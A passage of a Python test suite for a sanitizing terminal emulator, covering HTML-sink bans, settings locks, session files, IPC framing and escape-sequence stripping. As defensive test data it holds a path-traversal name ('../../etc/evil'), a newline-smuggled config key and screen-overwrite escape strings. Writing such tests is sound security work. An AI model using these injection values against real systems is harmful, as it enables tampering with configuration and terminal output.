ok(set(S.THEMES) == {'dark', 'light'}, 'themes')
# The light theme is "black on white": the foreground must be PURE black, not a soft
# grey. A grey foreground renders every glyph anti-aliased with no fully-black pixels --
# soft and less legible than a standard terminal (and it broke the homepage hero
# comparison). Guard the contrast contract at both ends of the light theme.
eq(S.THEMES['light'], ('#ffffff', '#000000'), 'light theme is pure black on white')

# --- HTML-injection safety: the widget layer must not use an HTML sink --------
# secure-terminal shows output via QPlainTextEdit.insertText (plain text), never
# an HTML-rendering path, so a printed "<b>" or "<script>" is inert. Guard that
# no forbidden API creeps in.
pkg_dir = os.path.dirname(os.path.abspath(S.__file__))
forbidden = ['setHtml', 'insertHtml', 'appendHtml', 'setMarkdown',
             'QTextBrowser', 'mightBeRichText', '.toHtml(']
# Qt 6.14 flips the default text format AutoText -> PlainText, so a QLabel given
# HTML markup MUST declare RichText or it renders literal tags. These are the
# only intended rich sinks (_InfoLabel + clipboard-read + About in main.py;
# review stats panel; codepoint-popup note). Pin the per-file count so dropping
# a setTextFormat(RichText) fails HERE -- the breakage is otherwise silent on
# today's Qt 6.8 (still auto-detects HTML) until the 6.14 flip. Scope: catches a
# removed sink, not a NEW html label added without RichText (that needs dataflow
# we deliberately do not parse); the plain-label guard in test_widget covers the
# popup path from the other direction.
expected_rich = {'terminal.py': 1, 'main.py': 3, 'review.py': 1}
# A missing file is a FAIL, not a skip: a renamed module must not drop out of
# this scan unnoticed (dialog.py -> review.py did exactly that).
for name in ('terminal.py', 'main.py', 'review.py'):
    path = os.path.join(pkg_dir, name)
    src = None
    try:
        with open(path, encoding='utf-8') as handle:
            src = handle.read()
    except OSError as exc:
        ok(False, 'HTML-sink scan cannot read %s: %s' % (name, exc))
    if src is None:
        continue
    for bad in forbidden:
        ok(bad not in src, 'HTML sink %r absent from %s' % (bad, name))
    n_rich = src.count('setTextFormat(Qt.TextFormat.RichText)')
    ok(n_rich == expected_rich[name],
       '%s keeps its %d explicit RichText sink(s), found %d (Qt 6.14 PlainText flip)'
       % (name, expected_rich[name], n_rich))

# --- fuzz harnesses must import names that still exist -----------------------
# The atheris harnesses live outside the package and are compiled only by the
# ClusterFuzzLite job, so a rename in the package breaks them where nothing
# routine looks (STRIP_BOX -> BOX did exactly that, and every nightly fuzz build
# failed for over a week). Resolve their imports statically, on every run.
import ast                                          # noqa: E402

repo_root = pkg_dir
for _ in range(5):                                  # .../usr/lib/python3/dist-packages/secure_terminal
    repo_root = os.path.dirname(repo_root)
fuzz_dir = os.path.join(repo_root, 'fuzz')


def module_level_names(source_path):
    """Names a module binds at top level (defs, classes, assignments, imports)."""
    with open(source_path, encoding='utf-8') as src_handle:
        tree = ast.parse(src_handle.read())
    names = set()
    for node in tree.body:
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef,
                             ast.ClassDef)):
            names.add(node.name)
        elif isinstance(node, ast.Assign):
            for target in node.targets:
                if isinstance(target, ast.Name):
                    names.add(target.id)
        elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
            names.add(node.target.id)
        elif isinstance(node, (ast.Import, ast.ImportFrom)):
            for alias in node.names:
                names.add(alias.asname or alias.name.split('.')[0])
    return names


ok(os.path.isdir(fuzz_dir), 'fuzz harness dir present (%s)' % fuzz_dir)
if os.path.isdir(fuzz_dir):
    exported = {}
    for name in sorted(os.listdir(pkg_dir)):
        if name.endswith('.py'):
            exported[name[:-3]] = module_level_names(os.path.join(pkg_dir, name))

    harnesses = sorted(n for n in os.listdir(fuzz_dir) if n.endswith('.py'))
    ok(len(harnesses) > 0, 'at least one fuzz harness present')
    for name in harnesses:
        with open(os.path.join(fuzz_dir, name), encoding='utf-8') as handle:
            tree = ast.parse(handle.read())
        for node in ast.walk(tree):
            if not isinstance(node, ast.ImportFrom):
                continue
            _impmod = node.module or ''
            if not _impmod.startswith('secure_terminal'):
                continue
            parts = _impmod.split('.')
            if len(parts) < 2:
                # `from secure_terminal import settings as SET` -- submodules.
                for alias in node.names:
                    ok(alias.name in exported,
                       'fuzz/%s: secure_terminal.%s exists' % (name, alias.name))
                continue
            submodule = parts[1]
            ok(submodule in exported,
               'fuzz/%s: module secure_terminal.%s exists' % (name, submodule))
            for alias in node.names:
                ok(alias.name in exported.get(submodule, set()),
                   'fuzz/%s: name %s.%s exists' % (name, submodule, alias.name))

# --- the coverage gate must select a thread-safe core ------------------------
# The mainwin suites run the Qt GUI + the SIGCHLD that reaps pty children under coverage.
# Under coverage's default C tracer (per-thread sys.settrace) the traced threads race Qt
# native code -> an intermittent SIGSEGV (exit 139) mid-gate (coveragepy#1316). The gate
# must select sys.monitoring (PEP 669), which does not use sys.settrace, to make that crash
# RARE; the runner's crash-signal retry backstops any residual. This guards the selection so
# it cannot be silently dropped (which would return the flake). Runner lives in the dist-ai
# repo, two levels up from this suite dir.
_cov_runner = os.path.normpath(os.path.join(
    os.path.dirname(os.path.abspath(__file__)),
    '..', '..', 'bin', 'secure-terminal-tests-coverage'))
ok(os.path.isfile(_cov_runner),
   'coverage runner present (%s)' % _cov_runner)
if os.path.isfile(_cov_runner):
    with open(_cov_runner, encoding='utf-8') as _crh:
        _cov_src = _crh.read()
    ok('COVERAGE_CORE=sysmon' in _cov_src and 'coverage.sysmon' in _cov_src,
       'coverage gate selects the thread-safe sys.monitoring core '
       '(guards the C-tracer SIGSEGV on the threaded ipc handoff)')
    # A feed_line_edits / sanitizer change that desyncs a coupled reference model
    # (test_corpus oracle, verify_formal Z3, absint INV) must not pass this gate while
    # failing the proofs. The coverage suites do NOT run verify_formal, so the gate runs
    # both proof suites as must-pass. (canary: a gate that drops the proof step goes
    # coverage-green while formally-red -- the exact false confidence this closes.)
    ok('for verify_suite in verify_formal verify_formal_absint' in _cov_src,
       'coverage gate runs verify_formal + verify_formal_absint as must-pass proofs')

# --- session persistence (pure JSON under a temp state dir) -------------------
import tempfile                                    # noqa: E402
# Save the env/module state the session+settings+ipc tests below mutate, and restore it
# before _run_cli() (see the restore just above the CLI section) -- otherwise the
# login-shell subprocess at 1390, and any later suite in the full multi-file gate,
# inherit throwaway XDG dirs and the shell hangs on a vanished state dir. Mirrors the
# NO_COLOR/TERM save+restore at the top of this file.
_env_saved = {k: os.environ.get(k) for k in ('XDG_STATE_HOME', 'XDG_RUNTIME_DIR')}
os.environ['XDG_STATE_HOME'] = tempfile.mkdtemp(prefix='st-session-')
from secure_terminal import session as SESS       # noqa: E402

eq(SESS.load(), [], 'no session -> empty list')
_tabs = [{'uid': 0, 'name': 'a', 'text': 'l1\nl2\nl3', 'zoom': 100},
         {'uid': 1, 'name': 'b', 'text': 'x'}]
SESS.save(_tabs)
eq(SESS.load(), _tabs, 'session round-trips')
# each tab's scrollback is its own log file; the index json holds no bulk text.
# The state lives under the per-instance subtree (SESS._state_dir(), default group).
import glob as _glob                                # noqa: E402
_sdir = SESS._state_dir()
eq(len(_glob.glob(os.path.join(_sdir, 'tab-*.log'))), 2, 'one log file per tab')
with open(SESS._log_path(0), encoding='utf-8') as _h:
    eq(_h.read(), 'l1\nl2\nl3', 'tab-0 log holds that tab scrollback')
with open(SESS.session_path(), encoding='utf-8') as _h:
    ok('l1\nl2\nl3' not in _h.read(), 'index json holds no scrollback text')
SESS.save(_tabs[:1])
eq(len(_glob.glob(os.path.join(_sdir, 'tab-*.log'))), 1,
   'stale per-tab log removed when the tab count shrinks')
SESS.clear()
eq(_glob.glob(os.path.join(_sdir, 'tab-*.log')), [],
   'clear removes every per-tab log')
eq(SESS.load(), [], 'cleared session -> empty')
eq(SESS.cap_text('\n'.join(str(i) for i in range(10)), 3), '7\n8\n9',
   'cap_text keeps the tail')
ok(len(SESS.cap_text('\n'.join(str(i) for i in range(9999)), 0).split('\n'))
   <= SESS.UNLIMITED_PERSIST_LINES, 'unlimited scrollback is capped')
with open(SESS.session_path(), 'w', encoding='utf-8') as _h:
    _h.write('{ not valid json')
eq(SESS.load(), [], 'corrupt session -> empty, no crash')

# --- settings drop-in: precedence, lexical order, .conf-only ------------------
from secure_terminal import settings as SET       # noqa: E402
_set_saved = (SET._system_dirs, SET._user_config_dir)
_sysd = tempfile.mkdtemp(prefix='st-sys-')
_usrd = tempfile.mkdtemp(prefix='st-usr-')
SET._system_dirs = lambda: [_sysd]                 # privileged (root) dir
SET._user_config_dir = lambda: _usrd               # user dir (highest)
with open(os.path.join(_sysd, '10-seed.conf'), 'w', encoding='utf-8') as _h:
    _h.write('theme=dark\nzoom=100\n')
with open(os.path.join(_usrd, '90-user.conf'), 'w', encoding='utf-8') as _h:
    _h.write('theme=light\n')
eq(SET.load().get('theme'), 'light', 'settings: user dir overrides system seed')
eq(SET.load().get('zoom'), '100', 'settings: un-overridden seed value kept')
with open(os.path.join(_usrd, '99-z.conf'), 'w', encoding='utf-8') as _h:
    _h.write('theme=dark\n')
eq(SET.load().get('theme'), 'dark', 'settings: lexical order, later file wins')
with open(os.path.join(_usrd, 'ignore.txt'), 'w', encoding='utf-8') as _h:
    _h.write('theme=light\n')
eq(SET.load().get('theme'), 'dark', 'settings: only .conf files are parsed')
SET.save({'colors': 'true'})
ok(SET.user_config_file().endswith('20_auto-generated.conf'),
   'settings: app writes 20_auto-generated.conf')
eq(SET.load().get('colors'), 'true', 'settings: written value loads back')
# a hand-maintained higher-numbered file overrides the app's own low-numbered file
with open(os.path.join(_usrd, '50_user.conf'), 'w', encoding='utf-8') as _h:
    _h.write('colors=false\n')
eq(SET.load().get('colors'), 'false',
   'settings: a hand-maintained 50_user.conf overrides 20_auto-generated.conf')
# a newline/CR in a value must not smuggle an extra KEY=value line into the file
SET.save({'colors': 'true', 'x': 'y\nosc_clipboard_read_always=true'})
ok('osc_clipboard_read_always' not in SET.load(),
   'settings: an embedded newline in a value cannot inject another key')

# admin lock: a privileged `lock=` makes a key non-overridable by the user dir
with open(os.path.join(_sysd, '20-lock.conf'), 'w', encoding='utf-8') as _h:
    _h.write('colors=false\nlock=colors\n')
with open(os.path.join(_usrd, '95-try.conf'), 'w', encoding='utf-8') as _h:
    _h.write('colors=true\n')
_lc = SET.load()
eq(_lc.get('colors'), 'false', 'settings: locked key keeps the admin value')
eq(list(_lc.violations), ['colors'], 'settings: ignored override recorded')
ok('colors' in _lc.locked, 'settings: lock reported')
# lock= ACCUMULATES across multiple .conf files in ONE privileged dir (not last-write-wins):
# an admin may split locks over 20-lock.conf + 30-lock2.conf, and last-write-wins would
# silently drop every lock but the last file's -- a lock BYPASS. Both must hold.
with open(os.path.join(_sysd, '30-lock2.conf'), 'w', encoding='utf-8') as _h:
    _h.write('lock=zoom\n')
_lc2 = SET.load()
ok('colors' in _lc2.locked and 'zoom' in _lc2.locked,
   'settings: lock= from several .conf files in one dir all apply (no last-write-wins bypass)')
# a later bare `lock=` (empty value) must NOT clear the accumulated locks -- else an empty
# drop-in silently unlocks every key (the same bypass, via the empty-value edge).
with open(os.path.join(_sysd, '40-empty.conf'), 'w', encoding='utf-8') as _h:
    _h.write('lock=\n')
_lc3 = SET.load()
ok('colors' in _lc3.locked and 'zoom' in _lc3.locked,
   'settings: an empty lock= in a later file does not clear accumulated locks')
# a user config cannot lock a key
with open(os.path.join(_usrd, '96-userlock.conf'), 'w', encoding='utf-8') as _h:
    _h.write('theme=light\nlock=theme\n')
ok('theme' not in SET.load().locked, 'settings: a user config cannot lock a key')
# privileged-only keys (remote_control): admin-only, no lock= needed
ok('remote_control' in SET.load().locked,
   'settings: remote_control is always privileged (auto-locked)')
with open(os.path.join(_usrd, '97-rc.conf'), 'w', encoding='utf-8') as _h:
    _h.write('remote_control=true\n')
eq(SET.load().get('remote_control'), None,
   'settings: a user config cannot enable remote_control')
with open(os.path.join(_sysd, '25-rc.conf'), 'w', encoding='utf-8') as _h:
    _h.write('remote_control=true\n')
eq(SET.load().get('remote_control'), 'true',
   'settings: only a privileged dir can enable remote_control')

# omit-default vs the SYSTEM layer: a user value equal to the BUILT-IN default but
# DIFFERENT from an unlocked system value must be WRITTEN, not omitted -- else the safer
# user choice is silently dropped and the less-safe system value re-applies on restart
# (a security downgrade). save() must compare against the EFFECTIVE lower-precedence
# value (the system layer when it sets the key), not the built-in default alone.
with open(os.path.join(_sysd, '15-sysdef.conf'), 'w', encoding='utf-8') as _h:
    _h.write('paste_warn=never\n')                 # unlocked, LESS-safe system policy
SET.save({'paste_warn': 'unicode'}, defaults={'paste_warn': 'unicode'})  # user picks the safer one
with open(SET.user_config_file(), encoding='utf-8') as _h:
    _uc = _h.read()
ok('paste_warn=unicode' in _uc,
   'settings: a user value equal to the built-in default but != an unlocked system value IS written')
eq(SET.load().get('paste_warn'), 'unicode',
   'settings: the safer user choice survives restart (not downgraded to system paste_warn=never)')
# control: with NO system override, the same value equal to the default IS omitted (pruned)
os.remove(os.path.join(_sysd, '15-sysdef.conf'))
SET.save({'paste_warn': 'unicode'}, defaults={'paste_warn': 'unicode'})
with open(SET.user_config_file(), encoding='utf-8') as _h:
    _uc2 = _h.read()
ok('paste_warn' not in _uc2,
   'settings: with no system override, a value equal to the built-in default is omitted')

# the settings file holds security toggles -> it must be 0600 (no group/world bits),
# regardless of umask (a plain open('w') would leave it world-readable under a lax umask).
_um = os.umask(0)                    # permissive: the old umask-dependent write would leak bits
try:
    SET.save({'paste_warn': 'unicode'})
finally:
    os.umask(_um)
eq(os.stat(SET.user_config_file()).st_mode & 0o077, 0,
   'settings: the user config file is written 0600 regardless of umask (no group/world access)')

# --- ipc: single-instance socket helpers (Qt-free) ----------------------------
import struct                                          # noqa: E402
from secure_terminal import ipc as IPC                # noqa: E402
# a group name can never escape the socket directory (path traversal). The real
# containment property is that the group contributes NO directory component, so
# dirname(socket_path(anything)) is always the socket dir itself -- basename checks
# are tautological (see the canary) because basename() discards the very traversal.
_ipc_dir = IPC.socket_dir()
ok(os.path.dirname(IPC.socket_path('../../etc/evil')) == _ipc_dir
   and os.path.dirname(IPC.socket_path('a/b/c')) == _ipc_dir,
   'ipc: a group name cannot escape the socket directory')
# CANARY: the pre-fix check was basename(...).endswith('.sock') and '/' not in
# basename(...). Both are TRUE even for an escaping path -- basename() strips the
# directory (traversal included) and the name always ends in the appended '.sock' --
# so that form passes even if socket_path stops sanitizing. Pin the tautology here so
# its weakness is visible right beside the real containment check above.
_ipc_evil = IPC.socket_path('../../etc/evil')
ok(os.path.basename(_ipc_evil).endswith('.sock')
   and '/' not in os.path.basename(_ipc_evil),
   'ipc canary: the basename form is vacuously true even for a traversal input')
eq(IPC.socket_path(''), IPC.socket_path('default'), 'ipc: empty group -> default')
# Framer reassembles a length-prefixed frame across chunks
_fr = IPC.Framer()
_full = IPC.frame(b'hello')
ok(_fr.feed(_full[:3]) is None, 'ipc: framer waits for the length prefix')
eq(_fr.feed(_full[3:]), b'hello', 'ipc: framer returns the completed payload')
_over = IPC.Framer()
raised = False
try:
    _over.feed(struct.pack('<I', 1 << 30) + b'x')
except ValueError:
    raised = True
ok(raised, 'ipc: an over-long frame is rejected')
# no server in a fresh group -> no reply (client would start a new instance)
os.environ['XDG_RUNTIME_DIR'] = tempfile.mkdtemp()
ok(IPC.send_request('nobody-home', {'op': 'ping'}, timeout=0.2) is None,
   'ipc: no running instance -> None')
# D (ai-review): a framed NON-dict reply (a same-UID squatter answering '[]') must yield
# None, not a list -- callers use reply.get(), which would AttributeError on a list.
_d_saved_recv = IPC._recv_framed
_d_saved_sock = IPC.socket.socket


class _FakeSockD:
    def settimeout(self, _t):
        pass

    def connect(self, _p):
        pass

    def sendall(self, _b):
        pass

    def close(self):
        pass


try:
    IPC.socket.socket = lambda *_a, **_k: _FakeSockD()
    IPC._recv_framed = lambda _c, _deadline: b'[]'   # _recv_framed(sock, deadline)
    ok(IPC.send_request('x', {'op': 'ping'}) is None,
       'D: send_request returns None for a framed non-dict reply (not a list)')
finally:
    IPC.socket.socket = _d_saved_sock
    IPC._recv_framed = _d_saved_recv

# Restore the env/module state mutated above (see the save at ~1235) BEFORE _run_cli
# spawns subprocesses that inherit os.environ: a throwaway XDG_STATE_HOME/RUNTIME_DIR
# hangs the login shell at the 1390 EOF test, and any later suite in the full gate
# would otherwise inherit them too.
for _k, _v in _env_saved.items():
    if _v is None:
        os.environ.pop(_k, None)
    else:
        os.environ[_k] = _v
SET._system_dirs, SET._user_config_dir = _set_saved

# --- CLI: the sanitizing pty wrapper shares the sanitize core ------------------
import subprocess                                   # noqa: E402


def _run_cli(args, timeout=30):
    """Run secure-terminal-cli with `args` (a list), stdin from /dev/null, and
    return (stdout_text, exit_code). Invoked via the module so PYTHONPATH from
    the running suite locates it in a checkout."""
    code = ('import sys\n'
            'from secure_terminal.cli import main\n'
            'sys.exit(main(%r))\n' % (args,))
    proc = subprocess.run(
        [sys.executable, '-c', code],
        env=dict(os.environ, PYTHONPATH=os.pathsep.join(sys.path)),
        stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
        stderr=subprocess.DEVNULL, timeout=timeout)
    return proc.stdout.decode('utf-8', 'replace'), proc.returncode


# printf interprets the backslash-octal, so pass LITERAL backslashes (a single
# Python backslash would be interpreted here and then double-encoded through argv)
# box mode: escapes removed, text kept, bidi neutralized to _
_o, _ = _run_cli(['--mode', 'box', '--', 'printf',
                  'X\\033[31mRED\\033[0m Y\\342\\200\\256Z'])
ok('\x1b' not in _o and 'RED' in _o, 'cli box: escapes gone, text kept')
ok('_' in _o and chr(0x202E) not in _o, 'cli box: bidi -> _')
# show mode: printable non-ASCII kept, escapes still gone
_o, _ = _run_cli(['--mode', 'show', '--', 'printf', 'caf\\303\\251 \\033[1mB\\033[0m'])
ok(chr(0x00E9) in _o and '\x1b' not in _o, 'cli show: unicode kept, escapes gone')
# reveal mode: non-ASCII as <U+XXXX>
_o, _ = _run_cli(['--mode', 'reveal', '--', 'printf', 'a\\342\\200\\256b'])
ok('<U+202E>' in _o, 'cli reveal: bidi as <U+XXXX> badge')
# the child exit code is forwarded
_o, _rc = _run_cli(['--', 'sh', '-c', 'exit 42'])
eq(_rc, 42, 'cli forwards the child exit code')
# the two cursor controls (backspace, carriage return) pass through in box/show, so a
# TUI-style program's line edits work; the default (detail) mode BADGES them (visible).
_o, _ = _run_cli(['--mode', 'box', '--', 'printf', 'a\x08b\rc'])
ok('\x08' in _o and '\r' in _o, 'cli box keeps backspace and carriage return')
_o, _ = _run_cli(['--mode', 'detail', '--', 'printf', 'a\x08b\rc'])
ok('<U+0008 BACKSPACE>' in _o and '<U+000D CARRIAGE RETURN>' in _o
   and '\x08' not in _o and '\r' not in _o,
   'cli detail badges backspace and carriage return (does not relay the raw control)')
# state mode: every character (incl printable ASCII) is a <U+XXXX> badge
_o, _ = _run_cli(['--mode', 'state', '--', 'printf', 'Hi'])
ok('<U+0048>' in _o and '<U+0069>' in _o, 'cli state badges every character')
# any other control character is neutralized to _ in box mode
_o, _ = _run_cli(['--mode', 'box', '--', 'printf', 'x\x01y'])
ok('_' in _o and '\x01' not in _o, 'cli box: a control char (SOH) becomes _')
# the default mode is detail: the same control char is named, raw byte gone
_o, _ = _run_cli(['--', 'printf', 'x\x01y'])
ok('<U+0001' in _o and '\x01' not in _o,
   'cli default mode is detail (SOH shown as a <U+0001> badge, raw byte gone)')
# a standalone BEL is a bell signal, not content: dropped, not shown as _ (so x
# and y stay adjacent) and never leaked as a raw 0x07.
_o, _ = _run_cli(['--', 'printf', 'x\x07y'])
ok('\x07' not in _o and 'xy' in _o.replace('\r', ''),
   'cli drops a standalone BEL (not shown, not leaked)')
# no command -> the login shell, which exits CLEANLY (rc 0) on our stdin EOF (must not hang).
# A bare isinstance(_rc, int) was vacuous (subprocess.run always yields an int); assert the
# real properties: it did not hang (TimeoutExpired -> explicit FAIL, not a script-aborting
# traceback) and it exited 0 (a startup crash would exit non-zero and be caught).
try:
    _o, _rc = _run_cli(['--mode', 'box'], timeout=15)
    ok(_rc == 0, 'cli default shell exits cleanly (rc 0) on stdin EOF, not a crash')
except subprocess.TimeoutExpired:
    ok(False, 'cli default shell HUNG on stdin EOF (timed out)')

# --- feed_line_edits: the line-mode logical-cell editor -----------------------
def _line(raw, mode='box', prev=None, col=0, sgr=None):
    """Feed raw into a fresh (or given) line buffer; return (completed_display,
    current_display) rendered under `mode`."""
    cells = prev if prev is not None else []
    comp, cells, col, _sgr, _w, _rp6 = S.feed_line_edits(cells, col, sgr or {}, raw)
    render = lambda cs: ''.join(S.render_output(c, mode) for c, _ in cs)
    return [render(c) for c in comp], render(cells), cells, col


# backspace over a reveal badge deletes the WHOLE character (the #119 fix): the
# shell emits \b (one logical cell) then erase-to-EOL; the 8-column badge goes.
_, cur, cells, col = _line('echo ' + chr(0x20AC), 'reveal')
eq(cur, 'echo <U+20AC>', 'reveal badge rendered')
_, cur, cells, col = _line('\b\x1b[K', 'reveal', prev=cells, col=col)
eq(cur, 'echo ', 'backspace+erase removes the whole reveal badge (#119)')

# history recall: \r, reprint, erase-to-EOL clears the longer previous line (#4)
_, _, cells, col = _line('echo aaaaaa')
_, cur, cells, col = _line('\rls\x1b[K', prev=cells, col=col)
eq(cur, 'ls', 'CSI K erases the residue of a longer recalled line (#4)')

# line-local CSI ops
eq(_line('abc\x1b[2DX')[1], 'aXc', 'CSI D (back) then overwrite')
eq(_line('abc\x1b[2GX')[1], 'aXc', 'CSI G (column) then overwrite')
eq(_line('ab\x1b[5CX')[1], 'ab     X',
   'CSI C (forward) pads blanks to the target column (unbounded mode too)')
eq(_line('abcdef\x1b[3G\x1b[K')[1], 'ab', 'CSI 0K erases from the cursor to EOL')
# CSI 2K erases the whole line but, per ECMA-48, does NOT move the cursor (like
# n=0/n=1) -- the line becomes col blanks with the cursor at its end.
eq(_line('abc\x1b[2K')[1], '   ', 'CSI 2K erases the line to blanks, cursor kept')
# so text after a bare 2K lands at the held column, not homed to 0
eq(_line('abc\x1b[2Kdef')[1], '   def',
   'CSI 2K keeps the cursor: following text lands at its column, not column 0')
# the common redraw (CR then 2K) still clears to empty -- col is already 0 there
eq(_line('abc\r\x1b[2K')[1], '', 'CSI 2K after CR clears to empty (cursor at 0)')

# SECURITY: vertical / absolute cursor escapes are stripped -- a program can
# never leave the current line or reach the scrollback.
comp, cur, _, _ = _line('safe\x1b[2A\x1b[Hpwn\x1b[10;5H!')
eq((comp, cur), ([], 'safepwn!'),
   'vertical/absolute escapes stripped; everything stays on one line')
# and no escape byte ever survives into a cell
_, cur, _, _ = _line('a\x1b[31m\x1b]0;t\x07b\x1bZ', 'box')
ok('\x1b' not in cur, 'no ESC byte survives feed_line_edits')

# ==============================================================================
# BYPASSES -- a control routed AROUND rather than broken head-on.
# ==============================================================================

def _cells_render(raw, mode='detail', line_editing='full', max_line=0):
    """Render `raw` the way the WIDGET does: through the cell model, then through
    cells_to_runs. Distinct from render_output(), which the CLI wrapper uses -- a
    leak can exist in one path and not the other, so tests must drive this one."""
    comp, cells, _col, _sgr, wraps, _rp6 = S.feed_line_edits(
        [], 0, {}, raw, max_line, line_editing)
    runs, _prefix = S.cells_to_runs(comp, cells, mode, False, wraps=wraps)
    return ''.join(text for text, _key in runs)


# --- read-safe / append-only make escape-driven editing append-only -----------
# The four line-local CSI ops exist so a shell's line editor can redraw the line
# you are typing. In read-safe (and append-only) they must be CONSUMED but inert:
# no cursor move, no erase, and no leftover partial sequence on screen -- so a
# program can no longer overwrite via escapes what it already printed.
_le_raw = 'STATUS=FAIL\x1b[2KSTATUS=PASS'
_le_on = S.feed_line_edits([], 0, {}, _le_raw, 0, 'full')[1]
_le_off = S.feed_line_edits([], 0, {}, _le_raw, 0, 'read-safe')[1]
eq(''.join(c for c, _ in _le_on), ' ' * 11 + 'STATUS=PASS',
   'full: 2K blanks the line but keeps the cursor (ECMA-48), so the '
   'redraw text lands at the held column; a shell redraw repositions with CR')
eq(''.join(c for c, _ in _le_off), 'STATUS=FAILSTATUS=PASS',
   'read-safe: the erased text survives -- append-only against escapes')
ok(all(ch != '\x1b' for ch, _ in _le_off),
   'read-safe: the escape is consumed, not left on screen as [2K')
# the other three ops are equally inert, and leave no residue
for _op, _seq in (('cursor-forward', '\x1b[4C'), ('cursor-back', '\x1b[2D'),
                  ('cursor-column', '\x1b[1G')):
    _cells = S.feed_line_edits([], 0, {}, 'abc' + _seq + 'z', 0, 'read-safe')[1]
    _text = ''.join(c for c, _ in _cells)
    eq(_text, 'abcz', 'read-safe: %s is inert and leaves no residue' % _op)
# read-safe: \r and \b are raw control bytes, NOT escapes: still honored, which is
# why read-safe is append-only against escapes rather than against every byte.
_cr_off = S.feed_line_edits([], 0, {}, 'FAIL\rPASS', 0, 'read-safe')[1]
eq(''.join(c for c, _ in _cr_off), 'PASS',
   'read-safe: carriage return still overwrites (a raw byte, not an escape)')
# append-only: \r and \b are ALSO neutralized. CR completes the line (frame kept on
# its own line, flagged with the suppressed _REDRAW_MARK); BS is dropped. So the
# current line can never be overwritten.
_ao_comp, _ao_cur, _, _, _, _rp6 = S.feed_line_edits([], 0, {}, 'FAIL\rPASS', 0, 'append-only')
eq([c for c, _ in _ao_comp[0]], list('FAIL') + [' '],
   'append-only: CR keeps FAIL on its own completed line (+ redraw marker cell)')
ok(_ao_comp[0][-1] == S._REDRAW_MARK and ''.join(c for c, _ in _ao_cur) == 'PASS',
   'append-only: the completed line carries the redraw marker; PASS is a fresh line')
_ao_bs = S.feed_line_edits([], 0, {}, 'abc\b\bX', 0, 'append-only')[1]
eq(''.join(c for c, _ in _ao_bs), 'abcX',
   'append-only: backspace is neutralized (no overwrite), so text only grows')
# append-only + a bash-order prompt flush with a neutralized \b on the flushed line: the
# line carries BOTH the redraw marker and the no-trailing-newline marker.
_ao_pf = S.feed_line_edits([], 0, {}, 'abc\b' + S.PROMPT_START + 'X', 0, 'append-only')[0]
ok(_ao_pf and S._REDRAW_MARK in _ao_pf[0] and S._NO_NEWLINE_MARK in _ao_pf[0],
   'append-only: a \\b before a prompt-flush flags the flushed line redraw + no-newline')
# the default is full, so an omitted argument keeps today's behaviour
eq(S.feed_line_edits([], 0, {}, _le_raw)[1], _le_on,
   'line_editing defaults to full (omitting it changes nothing)')


# --- BYPASS: the ECMA-48 escape grammar, not just the arms we remembered -------
# An escape is ESC + intermediate bytes (0x20-0x2F) + a final byte (0x30-0x7E).
# A sequence the stripper does not MATCH is not neutralized -- the lone ESC is
# merely dropped and the REST renders as ordinary text, unmarked. That routes
# around the marking guard instead of defeating it: the charset designators
# (ESC ( B, which every terminfo `sgr0` emits, and ESC ( 0 for line drawing) used
# to print "(B" / "(0", and ESC c / ESC 7 / ESC # 8 printed their final byte.
# Sweep the WHOLE grammar, both render paths, so a future narrowing cannot
# reintroduce a hole one hand-picked case would miss.
# these open a LONGER form (CSI/OSC/DCS/SOS/PM/APC, the ESC k Screen/tmux title, and
# the SS2/SS3 single shifts, which take one graphic byte), so they are not two-byte escapes
_INTRODUCERS = '[]PX^_NOk'
_ESC_LEAK = []
for _f in range(0x30, 0x7F):
    if chr(_f) in _INTRODUCERS:
        continue
    _seq = '\x1b' + chr(_f)
    if _cells_render('A' + _seq + 'B') != 'AB' or \
            S.render_output('A' + _seq + 'B', 'detail') != 'AB':
        _ESC_LEAK.append(_seq)
eq(_ESC_LEAK, [], 'every two-byte escape ESC+final is consumed whole, no leak')

_ESC_LEAK = []
for _i in ' !"#$%&\'()*+,-./':                    # every intermediate byte
    for _f in range(0x30, 0x7F):
        _seq = '\x1b' + _i + chr(_f)
        if _cells_render('A' + _seq + 'B') != 'AB' or \
                S.render_output('A' + _seq + 'B', 'detail') != 'AB':
            _ESC_LEAK.append(_seq)
eq(_ESC_LEAK, [],
   'every ESC+intermediate+final escape (charset designators, DECALN) is consumed')

# The named real-world offenders, spelled out so a failure names the attack.
eq(_cells_render('A\x1b(0B'), 'AB', 'ESC ( 0 (line-drawing charset) leaks no "(0"')
eq(_cells_render('A\x1b(B\x1b[mB'), 'AB', 'terminfo sgr0 (ESC ( B ESC [ m) leaks no "(B"')
eq(_cells_render('A\x1bcB'), 'AB', 'RIS (ESC c) leaks no "c"')
eq(_cells_render('A\x1b7B\x1b8C'), 'ABC', 'DECSC/DECRC (ESC 7 / ESC 8) leak no digit')
eq(_cells_render('A\x1b#8B'), 'AB', 'DECALN (ESC # 8) leaks no "#8"')

# SS2 / SS3 take the ONE graphic byte after them, so they are three bytes: a
# two-byte-only strip leaves that byte on screen. Sweep the whole graphic range.
_ESC_LEAK = []
for _shift in 'NO':
    for _g in range(0x20, 0x7F):
        _seq = '\x1b' + _shift + chr(_g)
        if _cells_render('A' + _seq + 'B') != 'AB' or \
                S.render_output('A' + _seq + 'B', 'detail') != 'AB':
            _ESC_LEAK.append(_seq)
eq(_ESC_LEAK, [], 'SS2/SS3 (ESC N / ESC O) consume their shifted byte, no leak')

# ...and the stripper must not become GREEDY: a byte that cannot be an escape
# final (a control byte) is not part of the sequence and must survive. The BEL
# case is the sharp one -- 0x07 sits just below the 0x30 final-byte floor, so a
# wider class would eat it and silence the bell instead of ringing it.
_comp, _cur, _, _ = _line('A\x1b\nB')
eq((_comp, _cur), (['A'], 'B'), 'ESC before a newline does not swallow the newline')
eq(_cells_render('A\x1b\x07B'), 'AB', 'ESC before a BEL does not swallow the BEL handling')
ok(S.has_bell('\x1b\x07'), 'a BEL after a bare ESC is still a bell, not an escape final')
# RIS is consumed for DISPLAY yet must still be SEEN by the clear-screen notice:
# stripping and detection read the same bytes and must not disagree.
eq(_cells_render('A\x1bcB'), 'AB', 'RIS renders nothing')
ok(S.wants_clear('\x1bc'), 'RIS is still detected as a screen clear')
# a malformed CSI introducer followed by a real sequence: the dead introducer is
# consumed, and the sequence after it is still handled normally
eq(_cells_render('\x1b[' + '\x1b[31mx\x1b[0m'), 'x',
   'a dangling CSI introducer is consumed without eating the next sequence')

